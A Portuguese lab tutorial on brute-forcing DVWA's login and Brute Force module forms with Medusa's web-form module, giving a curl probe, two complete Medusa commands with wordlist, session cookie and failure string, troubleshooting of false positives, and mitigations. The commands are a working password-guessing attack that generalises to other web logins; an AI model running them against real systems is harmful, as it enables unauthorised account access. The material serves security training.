# 03 — Cenário 2: Automação em Formulário Web (DVWA) com Medusa

## 1. Objetivo

Demonstrar como o módulo **`web-form`** do **Medusa** pode automatizar tentativas de autenticação em aplicações web quando não há proteção efetiva contra força bruta (como ocorre no nível **`low`** da **DVWA** — *Damn Vulnerable Web Application*).

---

## 2. Preparação na DVWA

1. Acesse `http://192.168.56.102/dvwa/` pelo navegador no Kali Linux.
2. Faça login (`admin` / `password` no ambiente padrão) e vá em **DVWA Security**.
3. Defina o nível como **`low`**.
4. Observe os dois endpoints relevantes da DVWA:
   - **Página de login principal:** `/dvwa/login.php` (usa `POST` e, dependendo da versão, pode incluir campo oculto `user_token` anti-CSRF).
   - **Módulo Brute Force interno:** `/dvwa/vulnerabilities/brute/` (usa `GET` no nível `low`, recebe `username`, `password` e `Login=Login`, e exibe `"Username and/or password incorrect."` quando falha).

---

## 3. Inspecionando a Requisição HTTP

Antes de montar o comando do Medusa, é essencial inspecionar exatamente o que a aplicação espera receber e como ela sinaliza erro de login.

No navegador, pressione `F12` → aba **Network (Rede)** → tente um login inválido → inspecione:

- **URL / caminho do formulário** (ex.: `/dvwa/vulnerabilities/brute/` ou `/dvwa/login.php`);
- **Método HTTP** (`GET` ou `POST`);
- **Nomes exatos dos campos** (`username`, `password`, `Login`);
- **Cookie de sessão** (`PHPSESSID=...; security=low`);
- **Mensagem literal de falha** no corpo HTML da resposta (ex.: `Username and/or password incorrect.` ou `Login failed`).

Você também pode inspecionar rapidamente a resposta pelo terminal usando `curl`:

```bash
curl -i -b "PHPSESSID=SEU_SESSION_ID; security=low" \
  "http://192.168.56.102/dvwa/vulnerabilities/brute/?username=admin&password=teste&Login=Login"
```

---

## 4. Executando o Teste com Medusa (`web-form`)

> **Importante:** Substitua `SEU_SESSION_ID` pelo valor atual do cookie `PHPSESSID` exibido no seu navegador.

### Opção A — Módulo Brute Force da DVWA (método `GET`, nível `low`)

```bash
medusa -h 192.168.56.102 \
  -u admin \
  -P wordlists/senhas-comuns.txt \
  -M web-form \
  -m FORM:"dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=^USER^&password=^PASS^&Login=Login" \
  -m COOKIE:"PHPSESSID=SEU_SESSION_ID; security=low" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -t 2 \
  -f
```

### Opção B — Formulário de login (`/dvwa/login.php`, método `POST`, sem token CSRF)

```bash
medusa -h 192.168.56.102 \
  -u admin \
  -P wordlists/senhas-comuns.txt \
  -M web-form \
  -m FORM:"dvwa/login.php" \
  -m FORM-DATA:"post?username=^USER^&password=^PASS^&Login=Login" \
  -m COOKIE:"PHPSESSID=SEU_SESSION_ID; security=low" \
  -m DENY-SIGNAL:"Login failed" \
  -t 2 \
  -f
```

### Explicação dos argumentos específicos do módulo `web-form`

| Opção `-m` | Função |
| --- | --- |
| `FORM` | Caminho relativo do formulário ou endpoint que processa o login. |
| `FORM-DATA` | Define método (`get?` ou `post?`) e parâmetros. `^USER^` e `^PASS^` são placeholders substituídos pelo Medusa. |
| `COOKIE` | Envia o cookie de sessão necessário para manter o contexto autenticado/nível da DVWA. |
| `DENY-SIGNAL` | String presente na resposta quando o login **falha**. Quando ela **não** aparece, o Medusa assume sucesso. |

### Observação sobre versões mais novas com CSRF (`user_token`)

Versões mais recentes do DVWA incluem um campo oculto `user_token` (token anti-CSRF) na página `login.php` e nos níveis **`high`** e **`impossible`** do módulo *Brute Force*. Como o módulo `web-form` do Medusa é simples e não renova tokens dinâmicos automaticamente a cada tentativa, um token anti-CSRF já dificulta diretamente esse tipo de automação básica.

---

## 5. Validação e Falsos Positivos

No módulo `web-form`, **falsos positivos são comuns** se:

- O `PHPSESSID` expirar durante o teste (a aplicação redireciona para a página de login e o `DENY-SIGNAL` não aparece).
- A string em `DENY-SIGNAL` contiver erro de digitação ou diferir em maiúsculas/minúsculas.
- A aplicação retornar erro HTTP `500` ou página em branco sob excesso de *threads*.

Por isso, sempre valide o par usuário/senha encontrado **manualmente** no navegador ou via `curl`, e mantenha o número de *threads* baixo (`-t 1` ou `-t 2`).

---

## 6. Recomendações de Mitigação

1. **Bloqueio progressivo e *rate limiting*:** limitar tentativas por IP e por conta (ex.: `mod_evasive`, Nginx `limit_req`, WAF ou middleware da aplicação).
2. **Tokens anti-CSRF dinâmicos** renovados a cada requisição (como demonstrado nos níveis `high` e `impossible` da DVWA).
3. **Atraso intencional (*backoff*):** adicionar tempo crescente após falhas consecutivas reduz a viabilidade de ataques online.
4. **CAPTCHA / desafio adaptativo** após múltiplas tentativas inválidas vindas da mesma origem ou conta.
5. **Mensagens genéricas de erro:** nunca revelar se foi o usuário ou a senha que estava incorreto (evita enumeração de contas).
6. **MFA e armazenamento seguro de senhas** com *hashing* robusto (`Argon2id` ou `bcrypt`).
7. **Uso de `POST` sobre HTTPS:** nunca enviar credenciais em parâmetros `GET`, pois elas ficam gravadas em histórico do navegador, logs de servidor e proxies.
